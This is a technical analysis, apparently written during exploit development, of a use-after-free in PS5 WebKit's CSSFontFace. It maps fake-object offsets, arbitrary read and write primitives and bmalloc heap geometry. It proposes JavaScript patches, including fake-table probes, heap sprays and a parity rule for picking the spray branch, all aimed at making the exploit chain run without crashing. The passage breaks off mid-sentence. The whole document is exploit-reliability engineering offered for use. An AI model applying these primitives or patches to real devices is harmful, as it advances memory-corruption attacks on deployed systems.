# CAL_ADD safety analysis — `FontFaceSet.add()` / `CSSFontFace::m_clients`

**Scope.** Static/source analysis only. Target: retail PS5 14.00 (`Neko.1400`),
sandboxed WebContent. Files analysed: `document/en/ps5/src/webkit/arw.js`,
`document/en/ps5/src/native/boot.js`, and upstream WebKit source. No hardware,
no commits, no edits to `arw.js`.

**Bottom line up front.**

* `font_sets[i].add(target)` reaches `CSSFontFace::addClient()` →
  `WeakHashSet<CSSFontFaceClient>::add()` → `HashTable<WeakPtr>::add()`. The
  exploit's `TABLE_OFFSET` (88) is the `m_clients.m_set.m_table` pointer. The
  hash table has **no pointer/size validation at all**; a bad table pointer is
  either a raw dereference fault or a wild bucket probe/write. A JS
  `try/catch` cannot intercept either.
* The CAL panic can be turned into `CAL_UNSAFE` **only by not writing to the
  model-predicted `T0`**, or by proving `T0`'s contents first. A
  `try { read_memory(T0,4) } catch {}` pre-check is **not viable**: the
  font/CSS read path dereferences the address with no validation, and SIGSEGV
  is not a JS exception.
* The best provably-panic-free fix is a *real-table* CAL probe: point
  `TABLE_OFFSET` at the live `victim_table` (a real WTF table that is already
  mapped and has valid metadata), use it as a liveness/consistency check, and
  drive the plan from the linear model / deferred stage validation. This can
  turn a branch-ambiguous boot into a clean `CAL_UNSAFE`.
* If the successful path must be preserved bit-for-bit, the next best option is
  a *same-chunk content pre-check* (read `T0-16..T0+8` and require the exact
  fake-table signature) **after** bootstrapping the arbitrary read earlier. It
  converts metadata-drift panics into `CAL_UNSAFE`; it cannot cover a genuinely
  unmapped `T0`.

---

## 0. Source version and confidence

The PS5 binary contains `D:/jenkinsjob/Neko.1400.PPR.Dist/neko/Source/WebCore/css/CSSFontFace.cpp`
and `Version/17.0 Safari/`, so it is a Sony WebKit fork. The lifetime bug the
exploit uses is WebKit bug 312202, fixed upstream in 2026 by
`db05eacaeb0c` / cherry-pick `37857d26` (`Use-after-free in
CSSFontFace::setStatus and CSSFontFace::pump`). The fix changes
`Vector<std::reference_wrapper<CSSFontFace>>` to `Vector<Ref<CSSFontFace>>` in
`CSSFontFaceSet::matchingFacesExcludingPreinstalledFonts` and
`FontFaceSet::load`. That is exactly the vulnerable state the PS5 build is in.

For layout I used the immediate pre-fix upstream tree (commit
`7fb37b392e51`, 2026-04-16). The exploit's offsets line up with the modern
`CSSFontFace` layout almost exactly:

| offset | field (modern `CSSFontFace`) | exploit constant |
|---:|---|---|
| 0 | `RefCountedAndCanMakeWeakPtr` word | `FACE_REF_OFFSET` |
| 8 | `m_propertiesOrCSSConnection` (Variant storage) | `PROPERTY_POINTER_OFFSET` |
| 16 | Variant index/tag | `PROPERTY_TAG_OFFSET` |
| 24 | `RefPtr<CSSValue> m_family` | `FAMILY_OFFSET` |
| 32 | `Vector<UnicodeRange> m_ranges` (ptr/cap/size) | `RANGE_*` |
| 48 | `FontFeatureSettings m_featureSettings` | — |
| 64 | `m_loadingBehavior` / `m_sizeAdjust` | `LOAD_BEHAVIOR_OFFSET` |
| 72 | `Vector<unique_ptr<CSSFontFaceSource>> m_sources` | `SOURCE_*` |
| 88 | `WeakHashSet<CSSFontFaceClient> m_clients.m_set.m_table` | `TABLE_OFFSET` |
| 96 | `m_clients.m_operationCountSinceLastCleanup` | `OP_COUNT_OFFSET` |
| 100 | `m_clients.m_maxOperationCountWithoutCleanup` | `MAX_OP_OFFSET` |
| 104 | `WeakPtr<FontFace> m_wrapper` | `WRAPPER_OFFSET` |
| ~130 | `m_status` + bitfields | `STATUS_OFFSET` |

The exact base-class packing and the few bytes around 130–170 are
Sony-build-specific; the **field identity** (properties variant, family,
ranges, sources, `m_clients`, wrapper) is confirmed by the exploit's own use of
each field and by the beacons (`STAGE_CONSUMER ... op=1|max=512`).

---

## 1. What `FontFaceSet.add(fontFace)` actually does

### 1.1 The JS→C++ call

`FontFaceSet::add(FontFace&)` in `Source/WebCore/css/FontFaceSet.cpp`:

```cpp
ExceptionOr<FontFaceSet&> FontFaceSet::add(FontFace& face)
{
    if (m_backing->hasFace(face.backing()))
        return *this;
    if (face.backing().cssConnection())
        return Exception(ExceptionCode::InvalidModificationError);
    m_backing->add(face.backing());
    return *this;
}
```

`face.backing()` returns `CSSFontFace&` from the intact C++ `FontFace` wrapper;
the wrapper's `m_backing` is a `Ref<CSSFontFace>` that points at the freed /
reclaimed object. So every `face.backing()` operation below dereferences the
192-byte ArrayBuffer (`winner_view`).

### 1.2 `hasFace` — no dereference

```cpp
bool CSSFontFaceSet::hasFace(const CSSFontFace& face) const
{
    for (auto& myFace : m_faces)
        if (myFace.ptr() == &face)
            return true;
    return false;
}
```

`m_faces` is `Vector<Ref<CSSFontFace>>` in this version. It compares
**pointers only**. `victim_table` is *not* the `FontFaceSet` table; there is no
hash table for `m_faces` in this build.

### 1.3 `cssConnection()` — reads the Variant tag, can dereference

```cpp
StyleRuleFontFace* CSSFontFace::cssConnection() const
{
    return WTF::switchOn(m_propertiesOrCSSConnection,
        [](const Ref<MutableStyleProperties>&) -> StyleRuleFontFace* { return nullptr; },
        [](const Ref<StyleRuleFontFace>& connection) { return connection.ptr(); });
}
```

`properties()`/`cssConnection()` read the Variant index at fake+16. With the
exploit's `PROPERTY_TAG_OFFSET = 0` the first alternative is selected and no
pointer is dereferenced. A wrong/out-of-range tag hits `switchOn`'s
`RELEASE_ASSERT`/fallback and is another raw crash path.

### 1.4 `CSSFontFaceSet::add` — the dangerous part

```cpp
void CSSFontFaceSet::add(CSSFontFace& face)
{
    face.addClient(*this);                     // (A) m_clients WeakHashSet
    m_cache.clear();
    if (face.cssConnection())
        m_faces.insert(m_facesPartitionIndex++, face);
    else
        m_faces.append(face);                  // (B) ref() at fake+0
    addToFacesLookupTable(face);               // (C) m_family CSSValue graph
    if (face.status() == CSSFontFace::Status::Loading
        || face.status() == CSSFontFace::Status::TimedOut)
        incrementActiveCount();                // (D) fake+130
    if (face.cssConnection()) { ... m_constituentCSSConnections.add(...); }
}
```

**(A) `face.addClient(*this)` → `m_clients.add(client)`.**

`m_clients` is a `WeakHashSet<CSSFontFaceClient>`:

```cpp
template<typename T, ...> class WeakHashSet {
    SetType m_set;                                         // HashSet<WeakPtr<T>>
    mutable unsigned m_operationCountSinceLastCleanup;     // fake+96
    mutable unsigned m_maxOperationCountWithoutCleanup;    // fake+100
};

AddResult add(const T& value) { amortizedCleanupIfNeeded(); return m_set.add(value); }
```

* `amortizedCleanupIfNeeded()` increments `m_operationCountSinceLastCleanup`
  and, if it exceeds `m_maxOperationCountWithoutCleanup`, calls
  `removeNullReferences()` which walks the table. The exploit sets
  `OP_COUNT=0`, `MAX_OP=512`, so the first add (count 1) skips cleanup.
* `HashSet::add` → `HashTable::add`:

```cpp
if (!m_table) expand(nullptr);           // (A1)
ValueType* table = m_table;              // (A2)  = fake+88
unsigned sizeMask = tableSizeMask();     // table[-2]  (T0-8)
unsigned i = h & sizeMask;               // (A3)
while (true) {
    entry = table + i;                   // (A4) raw read
    if (isEmptyBucket(*entry)) break;
    ...
    i = (i + probeCount) & sizeMask;
}
...
translate(*entry, key);                   // (A5) raw write of WeakPtr
setKeyCount(keyCount() + 1);              // table[-3] = T0-12
if (shouldExpand()) entry = expand(entry); // (A6) may rehash/free oldTable
```

The table metadata is stored **immediately before the bucket array**:

```cpp
static constexpr int tableSizeOffset        = -1;  // T0 - 4
static constexpr int tableSizeMaskOffset    = -2;  // T0 - 8
static constexpr int keyCountOffset         = -3;  // T0 - 12
static constexpr int deletedCountOffset     = -4;  // T0 - 16
```

This is exactly why the fake string in `arw.js` has a header at chars 12..27
(`deleted=0`, `keyCount=0`, `mask=0`, `size=0x00400000`) and a zero bucket at
chars 28..35. With `mask=0`, the probe index is always 0; with
`size=0x400000`, `shouldExpand()` is false; the write lands in the string and
`keyCount` increments. The calibration observes that write.

**(A2) is the CAL_ADD write target.** It is entirely attacker-controlled and
completely unvalidated.

**(B) `m_faces.append(face)`** calls `Ref<CSSFontFace>::ref()` → increments the
refcount word at fake+0. This is the `FACE_REF_OFFSET = 0x100` initialization.

**(C) `addToFacesLookupTable(face)`**:

```cpp
auto family = face.familyCSSValue();      // m_family, fake+24
if (!family) return;
auto familyName = AtomString { familyNameFromPrimitive(
    downcast<CSSPrimitiveValue>(*family)) };
auto addResult = m_facesLookupTable.add(familyName, Vector<Ref<CSSFontFace>>());
...
```

`familyCSSValue()` returns `m_family` (fake+24). `downcast` and
`familyNameFromPrimitive` dereference the fake `CSSValue` / `CSSPrimitiveValue`
graph. This is the **second** attacker-pointer dereference in `add`, separate
from `m_clients`. The exploit later configures this graph
(`configure_map_face` / `target.family = ...`); in `add_with()` during
calibration it is whatever `disarm_face()` left. `disarm_face()` does not clear
`m_family`; it clears sources/clients/status. If the reclaimed ArrayBuffer's
bytes at 24 are garbage, `add` can fault here before it ever reaches
`m_clients`. This matters for the "safe add" idea: a safe table pointer does
not make `add` globally safe unless `m_family` is also a valid fake graph.

**(D)** reads `m_status` at fake+130; no pointer dereference.

### 1.5 Validation summary

There is **no bounds check, no range check, no `isValid()`**, and no JS
exception path for a bad table pointer. The only JS-visible exception in
`FontFaceSet::add` is `InvalidModificationError` when
`face.backing().cssConnection()` is non-null. Everything in (A)–(D) assumes the
object is a valid `CSSFontFace`. A bad `m_clients.m_table` produces either:

* a direct fault at `T0-16..T0+8`, or
* a **wild probe**: garbage `sizeMask` makes `entry = T0 + (hash & mask)*8`,
  which can be gigabytes away from `T0`; the read/write then lands in an
  unmapped or unrelated page, or
* `shouldExpand()` firing on garbage metadata → `rehash()` walks the bogus
  table and `free()`s `oldTable - 16`, a wild free.

All three are uncatchable from JS.

---

## 2. Can CAL_ADD be made safe by choosing the table pointer?

### 2.1 The only candidate that is provably mapped and table-shaped

`victim_table` itself is a live WTF `HashTable` allocation (see §4). It has:

* a mapped allocation (it is the object we read the pointer from),
* real metadata at `victim_table-16..victim_table-1`,
* at least one real bucket (the client that adopted the fake face).

`prepare_face(victim_table)` followed by `font_sets[0].add(target)`:

* `m_clients.m_table = victim_table`;
* `amortizedCleanupIfNeeded` → fake+96 becomes 1, 1 ≤ 512, no cleanup;
* `HashTable::add` reads real `mask=7`, `keyCount=1`, `tableSize=8`;
* `sizeMask=7`, `hash & 7` picks a bucket; the new client is inserted;
* `keyCount 1→2`; `shouldExpand`: `(2+0)*2 >= 8*1` is false → **no rehash**;
* `table_now == victim_table`, `op == 1`, controls valid → `add_with`
  returns **true**.

So **yes: pointing `TABLE_OFFSET` at `victim_table` makes the add safe and makes
`add_with()`'s post-checks pass cleanly**. But it is not a calibration: no
sprayed string or line-dash array changed, so
`string_delta()` returns 0 hits and `scan_contexts('CAL_POST')` sees the
baseline. `run_calibration()` then falls through to
`INCONCLUSIVE_PAGE_RELATION` and fails cleanly.

`TABLE_OFFSET = 0` is also safe but fails differently: `HashTable::add` sees
`!m_table`, calls `expand(nullptr)`, allocates a fresh real table and writes
its pointer to fake+88 → `table_now != 0` → `CAL_ADD_TABLE_REPLACED` (clean
fail). It also leaks the new table because `disarm_face()` drops the only
pointer.

A scratch buffer with a fake header is safe **only if** (a) it is mapped, (b)
the 16 bytes at `t-16` are exactly `[deleted=0,key=0,mask=0,size=0x400000]`,
and (c) the bucket at `t` is empty. With those, the probe index is 0 and the
write is harmless. Without them the probe is wild even though `t` itself is
mapped.

### 2.2 Two-phase (safe probe, drop, then real add)

A safe probe + drop is useful but **does not certify `T0`**:

1. `prepare_face(victim_table)`; `font_sets[0].add(target)`; verify
   `table_now == victim_table && op == 1`; `drop_calibration_client()`.
   This proves the fake-face path, `m_family`, `m_status`, the `m_faces`
   bookkeeping and the real `m_clients` table all work.
2. `prepare_face(T0)`; `font_sets[0].add(target)`.

Step 1 cannot tell you whether the page at `T0` is mapped or whether `T0`
contains the fake string. The only way to know that is to read `T0`, and the
read has the same fault exposure as the write. So the two-phase probe removes
*non-T0* CAL crashes but leaves the original CAL panic untouched.

A safe probe can still be used as a **gate for the rest of the handoff**:
if `add_with(0, 'CAL_PROBE', victim_table)` fails, `CAL_UNSAFE` is the right
verdict (the fake object is malformed and the later stage add would be unsafe
too).

---

## 3. Is the read primitive fault-safe for an unmapped address?

**No.**

The arbitrary read is `FontFace.display`:

```cpp
String FontFace::display() const
{
    if (auto value = m_backing->display(); !value.isNull())
        return value;
    return autoAtom();
}

String CSSFontFace::display() const
{
    return properties().getPropertyValue(CSSPropertyFontDisplay);
}

const StyleProperties& CSSFontFace::properties() const
{
    return WTF::switchOn(m_propertiesOrCSSConnection, ...);  // fake+8 / tag fake+16
}
```

`pack_read_graph(base, address, length)` builds a fake
`MutableStyleProperties` / `CSSValue` graph in `winner_view` and points
`m_propertiesOrCSSConnection` at it. `getPropertyValue()` walks the fake
property list and returns a `CSSValue`; serializing it creates a `String` from
the attacker-supplied `address`/`length`. The copy is a plain `memcpy`/`StringImpl`
construction. There is no range check, no `isReadableRange`, no
`MallocPtr`/`CheckedPtr` — nothing that turns a bad pointer into a JS
exception.

The other read oracle used later, `range_exact()` →
`font_sets[2].check(font_css, codepoint)`, ends in
`CSSFontFace::rangesMatchCodePoint`:

```cpp
bool CSSFontFace::rangesMatchCodePoint(char32_t character) const
{
    if (m_ranges.isEmpty())
        return true;
    for (auto& range : m_ranges) {          // Vector pointer = attacker
        if (range.from <= character && character <= range.to)
            return true;
    }
    return false;
}
```

The display path dereferences the attacker `address`; the range path
dereferences the attacker `m_ranges` vector (fake+32) and each
`UnicodeRange`. Neither validates a pointer.

A second, subtler point applies to *any* "safe" `add` at `victim_table`:
`CSSFontFaceSet::add` also calls `addToFacesLookupTable(face)`, which reads
`face.familyCSSValue()` (`m_family`, fake+24) and, if non-null, dereferences it
as a `CSSPrimitiveValue`. `disarm_face()` does **not** clear `m_family`. A
fully safe probe must therefore also zero `m_family` (and keep the Variant tag
at fake+16 at 0) before calling `add`; otherwise `addToFacesLookupTable` can
fault before `m_clients` is ever touched.

Consequences:

* A `try { read_memory(T0, 4) } catch { verdict('CAL_UNSAFE','fail') }`
  pre-check **does not prevent the panic**. If `T0` is unmapped, the read
  faults exactly as the add would. If `T0` is mapped but wrong, the read may
  succeed and the check can reject — but that only covers the
  metadata-mismatch case, not the unmapped case.
* The check is also **not available at calibration time** with the current
  code: `pack_read_graph()` needs the fake object's own address (`backing`) as
  the graph base, and `backing` is only learned later in
  `run_preplaced_graph()` from `String(target.display)` using the pre-placed
  stage graph. Bootstrapping `backing` earlier would itself require a graph at
  a predicted (possibly wrong) address. This is a chicken-and-egg.

So the answer to Q3 is: raw dereference, no clamping, no catchable exception;
the read pre-check is **not a safe mapping oracle**.

---

## 4. What `victim_table` is, its size, and why `T0` is bad

### 4.1 `victim_table` is the face's client-set table

`victim_table = read_qword(winner_view, TABLE_OFFSET)` reads
`CSSFontFace::m_clients.m_set.m_table`. It is a WTF `HashTable` **bucket array
pointer**, not a `FontFaceSet` `m_faces` table. The bucket array layout is
`[metadata: deleted,keyCount,mask,size][bucket0][bucket1]...` and the pointer
points at `bucket0` (metadata at `-16`).

Allocation size:

```
metadataSize = max(4*sizeof(unsigned), alignof(ValueType)) = 16
minimumTableSize = 8
ValueType = WeakPtr<CSSFontFaceClient> = 8 bytes
allocation = 16 + 8*8 = 80 bytes = 0x50
```

That is why `arw.js` checks `(victim_table - 0x10) % 16 === 0`: the pointer is
allocation base + 16. It is in the same bmalloc size class as the 60-char
spray strings (`sizeof(StringImpl) + 60 ≈ 76 → 80`), which is what the
`0x50`-cell / `0xA0`-per-pair model exploits.

### 4.2 Why the *next page* is not guaranteed

`page0 = page_base_of(victim_table) + 0x4000` is only **address-adjacent**, not
allocation-adjacent. bmalloc's 1 MiB `Chunk` is subdivided into page classes
(`pageSize(pageClass) = (pageClass+1) * smallPageSize`, `smallPageSize = 4 KiB`
in current upstream; Sony's "classic bmalloc" may use a different page/line
geometry — the exploit's 204 cells per 0x4000 models a 16 KiB page). A page in
the same chunk belongs to whatever size class the allocator assigned to it; the
next 16 KiB block may be:

* a page of a different size class,
* a page that has not been carved/used by the 80-byte class yet,
* (if the fork commits lazily) not backed by physical memory,
* or simply not the page that the 60-char spray reached.

The existing guard only rejects crossing the 1 MiB chunk end:

```js
const real_chunk = victim_table - (victim_table % CHUNK_SIZE);
if (page0 >= real_chunk + CHUNK_SIZE) { verdict('INCONCLUSIVE_CAL_TARGET_CHUNK_BOUNDARY', ...); }
```

It does **not** prove that `page0` is mapped or that `T0-16` contains the fake
header. When the model is right, the calibration string really is at
`page0+0xa0` (object) / `page0+0xb4` (chars), `T0 = page0+0xd0` is its fake
bucket, and the add is harmless. When the model drifts, `T0` points at some
other 80-byte object (or a hole), the metadata is garbage, and the probe is
wild.

### 4.3 Upstream bmalloc commit behaviour (important nuance)

In upstream classic bmalloc, `Heap::allocateSmallChunk()` obtains the 1 MiB
chunk through `allocateLarge(..., chunkSize, chunkSize, ...)` → `vmAllocate`
(mmap RW) and sets `hasPhysicalPages=true` on every page of the chunk.
Decommit uses `vmDeallocatePhysicalPages` (`madvise(MADV_DONTNEED)` /
`MADV_FREE_REUSABLE`), which does **not** remove the mapping. Under that model,
any address inside a live chunk is readable, and the panic is *not* a page
fault: it is the wild probe / wild free from non-string metadata at `T0`
(§1.5). If Sony's bmalloc instead commits/unmaps per page, a genuine
unmapped-page fault is also possible. The distinction matters only for whether
a `T0`-content pre-check is itself safe; the `add` is unsafe either way.

### 4.4 Force-commit / choose a guaranteed target

* **Guaranteed target:** `victim_table` (the live 80-byte table) or the
  allocation base `victim_table-0x10`. Both are mapped and table-shaped. This
  is the safe-CAL primitive.
* **Force-commit `page0`:** allocate extra 60-char strings (same 80-byte size
  class) just before CAL. This advances the size-class frontier and may carve
  `page0`, but bmalloc's free-page selection is not guaranteed to be
  address-ordered, and the extra allocations perturb the very geometry being
  measured. Medium confidence, medium risk.
* **Same-page calibration:** target a cell in `page_base_of(victim_table)`
  instead of `page0`. That page is mapped by definition. But the cell may be a
  dash array rather than a string, and the index-to-pair relation is no longer
  the model's `page0` relation; this needs a new derivation, not a drop-in
  patch.

---

## 5. Can the fault be contained?

**No, not from JS on this target.**

* `try/catch` only catches JS exceptions; it cannot catch SIGSEGV/SIGBUS.
* WebKit does not expose a recoverable fault handler to author script. JSC's
  JIT fault handling is for its own guarded operations, not arbitrary userland
  loads in WebCore.
* Dedicated Workers and same-origin iframes run in the same WebContent process
  by default; a fault kills the process (and, on this console, the observed
  outcome is a stuck WebView / power cycle, not a recoverable tab crash).
  Cross-origin process isolation is not controllable from the page and is not
  something the exploit can rely on.
* The native stage that could install a `sigaction`/`setjmp` handler is only
  booted *after* calibration, so it cannot protect CAL_ADD.

Containment would require a separate helper process hosting the font
operation, which the userland chain does not have at this point.

---

## 6. Ranked patch options

All snippets are **proposals**; none are applied.

### Option A (recommended for “never panic”): real-table CAL probe, model/deferred branch, fail closed

Confidence: **high** that it cannot panic. Risk: **medium** that it turns a
branch-ambiguous boot into `CAL_UNSAFE` (a clean failure instead of a success).

Replace the `T0` block in `run_calibration()` with a probe against the live
table, and derive the plan from the model:

```js
// run_calibration(), after the pre_strings / pre_contexts checks.
const real_chunk = victim_table - (victim_table % CHUNK_SIZE);
const page0 = page_base_of(victim_table) + 0x4000;
if (page0 >= real_chunk + CHUNK_SIZE) {
  verdict('INCONCLUSIVE_CAL_TARGET_CHUNK_BOUNDARY|victimTable=0x' + hex64(victim_table), 'fail');
  return;
}

// Safe oracle: m_clients.m_table is a real, mapped WTF table with valid
// metadata.  This cannot wild-probe and cannot free an attacker pointer.
// Probe hygiene: make addToFacesLookupTable() take its early-out and keep
// cssConnection() on the null alternative.
put64(winner_view, FAMILY_OFFSET, 0);
put64(winner_view, PROPERTY_TAG_OFFSET, 0);
if (!add_with(0, 'CAL_PROBE', victim_table)) return;   // table_now == victim_table, op == 1
if (!drop_calibration_client()) return;

// No spray write.  Use the validated linear model; the branch is the only
// remaining unknown.  If it cannot be decided without the write, fail closed.
const shift = table_shift_of(victim_table & 0x3fff);
const stringIdx = EARLY_STRING_INDEX + shift;
const dashIdx = EARLY_DASH_INDEX + shift;
// Decide `branch` from an independent signal, or fail closed.  There is no
// reliable tableOff->branch function (0x36c0 appears as both string and dash
// in host.log), so a pure-model patch will fail some currently-good boots:
if (/* no independent branch signal */ true) {
  verdict('CAL_UNSAFE|model=branch-ambiguous|toff=0x' + hex64(victim_table & 0x3fff), 'fail');
  return;
}
```

Notes:

* `add_with(0,'CAL_PROBE',victim_table)` returns true because
  `keyCount 1→2` does not trigger `shouldExpand` on an 8-bucket table.
* Zeroing `m_family`/tag is required: without it, `addToFacesLookupTable`
  dereferences fake+24 before the safe table is used.
* `drop_calibration_client()` removes the face from `font_sets[0].m_faces`; the
  fake face's `m_clients` keeps a weak ref to `font_sets[0]`, which is
  harmless (the table is orphaned with the dangling face).
* The real success path is preserved only if the branch can be chosen. The
  current 630-run data shows the branch is **not** a function of `tableOff`
  (`0x36c0` appears as both string and dash), so a pure model patch will fail
  some boots that currently succeed. That is the price of “never panic”.

### Option B (recommended for preserving the success path): same-chunk content pre-check

Confidence: **medium-high** if PS5 bmalloc commits whole chunks (upstream
behaviour, §4.3). Risk: **low** to the success path; residual risk only if
`T0` is genuinely unmapped.

Add a pre-check that requires the exact fake-table signature before the add:

```js
function cal_table_signature_ok(t) {
  // Requires cal_read(addr, len) built on pack_read_graph/decode_css_string
  // AFTER `backing` (the fake object address) is known.
  const meta = cal_read(t - 16, 16);
  const bucket = cal_read(t, 8);
  if (!meta || !bucket) return false;
  return (
    read_uint32(meta, 0) === 0 &&                 // deletedCount
    read_uint32(meta, 4) === 0 &&                 // keyCount
    read_uint32(meta, 8) === 0 &&                 // tableSizeMask
    read_uint32(meta, 12) === HASH_TABLE_SIZE &&  // tableSize
    !has_non_zero(bucket, 0)                      // empty bucket 0
  );
}

// in run_calibration()
if (!cal_table_signature_ok(T0)) {
  verdict('CAL_UNSAFE|target=0x' + hex64(T0), 'fail');
  return;
}
if (!add_with(0, 'CAL_ADD', T0)) return;
```

This is a **1:1 success-preserving** check: on every currently successful run,
the bytes match. It converts the wild-probe/free cases into `CAL_UNSAFE`.

Caveat: with today's code there is no `cal_read` before CAL (see §3), so this
requires moving the `backing` bootstrap earlier — a larger refactor than the
snippet suggests. If `T0` is truly unmapped, `cal_read` faults like the add;
it does not fix that case.

A cheaper variant that uses only the **same-page** target (guaranteed mapped)
is possible but changes the index arithmetic; it is not a drop-in.

### Option C: force-commit the next page before the add

Confidence: **medium**. Risk: **medium** (heap perturbation; can move the very
geometry that CAL measures).

```js
// Just before CAL_ADD.  60 chars -> 80-byte size class, same as m_clients.
const cal_commit = new Array(256);
for (let i = 0; i < cal_commit.length; i++)
  cal_commit[i] = String.fromCharCode.apply(null, tchars);
```

This may carve `page0` (or not, depending on bmalloc's free-page order). It
also allocates inside the sensitive post-thenable window. Not recommended as
the primary fix.

### Option D: read pre-check via `read_memory(T0,4)`

Confidence: **low**. **Not viable.**

* No fault containment (§3, §5).
* No read primitive bootstrapped before CAL.
* It only rejects `T0` if the read succeeds and the content is wrong; the
  unmapped case is the same panic as the add.

### Option E: Worker/iframe containment

Confidence: **none**. Same process; SIGSEGV is fatal; no JS recoverable
handler. Not viable.

### Option F: cheap target guard (diagnostic only)

If all you want is to stop *obviously* bad targets from reaching `add`:

```js
if ((T0 & 0xf) !== 0 || page0 !== (T0 - 0xd0) ||
    T0 <= victim_table || T0 >= real_chunk + CHUNK_SIZE) {
  verdict('CAL_UNSAFE|target=0x' + hex64(T0), 'fail');
  return;
}
```

This never triggers on the current model (all successful `T0`s satisfy it), so
it will not convert the panic. Useful only as a sanity assertion.

---

## 7. Recommendation

1. **Do not attempt `add_with(0,'CAL_ADD',T0)` as the first reachable write.**
   It is the one write whose target is the unknown being measured; there is no
   JS-only safe way to probe it.
2. **Use `victim_table` as the CAL write target.** It is a real, mapped WTF
   table with valid metadata, and it makes `add_with`'s post-checks pass. That
   gives a genuine liveness/consistency oracle with zero panic risk.
3. **Preserve the success path only via a pre-check or a deferred plan.** If
   the goal is “never panic”, accept `CAL_UNSAFE` on branch-ambiguous boots
   (Option A). If the goal is “keep today's pass rate”, add the same-chunk
   content pre-check (Option B) *after* moving the `backing` bootstrap earlier;
   it covers the metadata-drift/wild-probe panic that the evidence most
   strongly supports, and only leaves the (upstream-bmalloc-inconsistent)
   genuine unmapped-page case.
4. **The `try { read_memory(T0,4) } catch {}` pre-check is not viable** as a
   panic guard. It can only be a content check, and it is not available before
   CAL in the current code.

If a single sentence is needed: *the safe-CAL primitive is the face's own live
`m_clients` table (`victim_table`), not the model-predicted spray address; make
that the only table the calibration ever writes to, and treat everything else
as `CAL_UNSAFE`.*

---

## 8. Follow-up: branch and index WITHOUT the CAL_ADD write

**Result: yes — there is a deterministic branch discriminator already present
before CAL, and it is the parity of the victim table's page-local 0x50-byte cell
index. It matches every identity-clean labeled run in `host.log`.** The index
does not need the write either: it is already computed by
`table_shift_of()`/`early_string_index`/`early_dash_index` in the thenable. The
CAL write's only unique information was the branch.

### 8.1 Method: use page-load segments, then identity-check

`host.log` is not in strict per-run order; beacons from a page load are delivered
out of order, and a few arrive after the next navigation. A naive “nearest
WINNER/SPLIT_TARGET” grouping produces false pairings (this is what made an
earlier pass see `0x36c0` as both branches). The reliable grouping used here:

1. Split `host.log` at `GET /document/en/ps5/src/main.js` (one page bootstrap per
   segment).
2. Accept a segment only if it has exactly one `WINNER` and one `CAL_TARGET`, and
   the address identities hold:
   * `page0 == page_base_of(table) + 0x4000`,
   * `CAL_TARGET table == page0 + 0xd0`,
   * `SPLIT_TARGET chunk == table - (table % 0x100000)`.
3. Take the measured branch from `STRING_SCAN hits=1|idx=...` (string),
   `CTX_SCAN tag=CAL_POST ... hits=1|baseline=1699` (dash), or the surviving
   `SPLIT_TARGET branch=...` for runs where the delta beacons were dropped.
4. Compute `cell = ((tableOff - 0x10) / 0x50)` where
   `tableOff = victim_table & 0x3fff`; note that `victim_table - 0x10` is the
   WTF table allocation base and all observed values are exactly 0x50-aligned.

### 8.2 The discriminator

```
alloc  = victim_table - 0x10                 // WTF HashTable allocation base
cell   = (alloc % PAGE_SIZE) / 0x50          // 0..203, page-local 80-byte cell
branch = (cell & 1) ? 'dash' : 'string'
idx    = branch === 'string' ? early_string_index : early_dash_index
```

Why this is structural, not a fitted lookup:

* `make_phase_plan()` already uses exactly this geometry: `PAGE_SIZE = 0x4000`,
  `0x50`-byte cells, 204 cells per page (`page_steps = floor(ordinal/204)`), and
  two cells (`0xA0`) per spray pair.
* The calibration slot is cell 2 of the page after the table's page:
  `slot0 = page0 + 0xa0`; `page0 = page_base_of(victim_table) + 0x4000`.
* With the table in cell `k` of its page, the number of cells from the table cell
  to the slot is `(204 - k) + 2 = 206 - k`. 204 and 2 are even, so the slot's
  phase is the parity of `k`.
* The pair spray allocates two adjacent cells per pair (string + its companion
  line-dash/state allocation). In the observed layout, even `k` puts the slot on
  the string arm and odd `k` puts it on the dash arm. The page-tail padding
  (`204 * 0x50 = 0x3fc0`, 0x40 bytes unused) does not enter the count because
  the model counts cells/ordinals, not raw bytes.

Equivalently, the branch is the parity of the table's *cell number*, not the
parity of `table_shift_of()` and not the absolute page index. `tableOff` is
only an encoding of the cell number: `cell = (tableOff - 0x10) / 0x50`.

### 8.3 Historical validation

Using the identity-clean segmentation above:

* **1043 labeled runs**, 24 distinct `tableOff` values, across the 1700/2000,
  1700/100, 1600/100, 1200/2000 and 1200/1000 variants.
* **Branch parity matches 1043/1043. Zero counterexamples.**
* Restricting to the current `+winscan+linemodel2` revision and current
  geometry (1700 pairs, 2000 faces, bias 11, 1510/1509): **290/290 branch
  matches and 290/290 index matches.**
* Restricting to the full current geometry across revisions: **897/897 branch
  matches** (the measured index has older-revision model residuals in a handful
  of offsets; those are not part of the current `table_shift_of` model and would
  have failed the old `INDEX_DRIFT` gate anyway).

Branch by actual `tableOff` (all 1043 identity-clean runs):

| tableOff | cell | branch | runs |
|---:|---:|---|---:|
| 0x000150 | 4 | string | 1 |
| 0x000330 | 10 | string | 13 |
| 0x0003d0 | 12 | string | 1 |
| 0x000470 | 14 | string | 3 |
| 0x001e10 | 96 | string | 1 |
| 0x003210 | 160 | string | 78 |
| 0x003260 | 161 | dash | 17 |
| 0x003300 | 163 | dash | 65 |
| 0x003350 | 164 | string | 3 |
| 0x0033f0 | 166 | string | 307 |
| 0x003440 | 167 | dash | 34 |
| 0x003490 | 168 | string | 6 |
| 0x0034e0 | 169 | dash | 95 |
| 0x003530 | 170 | string | 138 |
| 0x003580 | 171 | dash | 1 |
| 0x003620 | 173 | dash | 11 |
| 0x003670 | 174 | string | 10 |
| 0x0036c0 | 175 | dash | 165 |
| 0x003710 | 176 | string | 16 |
| 0x003760 | 177 | dash | 17 |
| 0x0038a0 | 181 | dash | 5 |
| 0x0038f0 | 182 | string | 34 |
| 0x003940 | 183 | dash | 6 |
| 0x003f80 | 203 | dash | 16 |

### 8.4 The earlier counter-evidence, resolved

* The earlier note “`0x36c0` appears as both string and dash” was a **grouping
  artifact**. With identity-clean segments, `0x36c0` is **165 dash / 0 string**
  and `0x3530` is **138 string / 0 dash**. No offset in the clean set is
  ambiguous.
* The single apparent `0x2130 → dash` counterexample is a **contaminated
  segment**: it contains a `WINNER table=0x1001bfa130` (cell 106, even, which
  would predict string) and a separate `CAL_TARGET/SPLIT_TARGET` for
  `table=0x1001a1c0d0` (a different page/run). The identity filter (`page0 ==
  align_up(table)+0x4000`) rejects it. The old run also logged
  `CAL_ADD_TABLE_REPLACED`, i.e. the add was a rehash, not the normal path.
* `winner idx` / `a=41` / `st=3` / `max=512` / the wrapper value / the carrier
  scan count do **not** predict the branch. The winner index varies while the
  branch stays with the table cell parity; the winner-scan fields are pristine
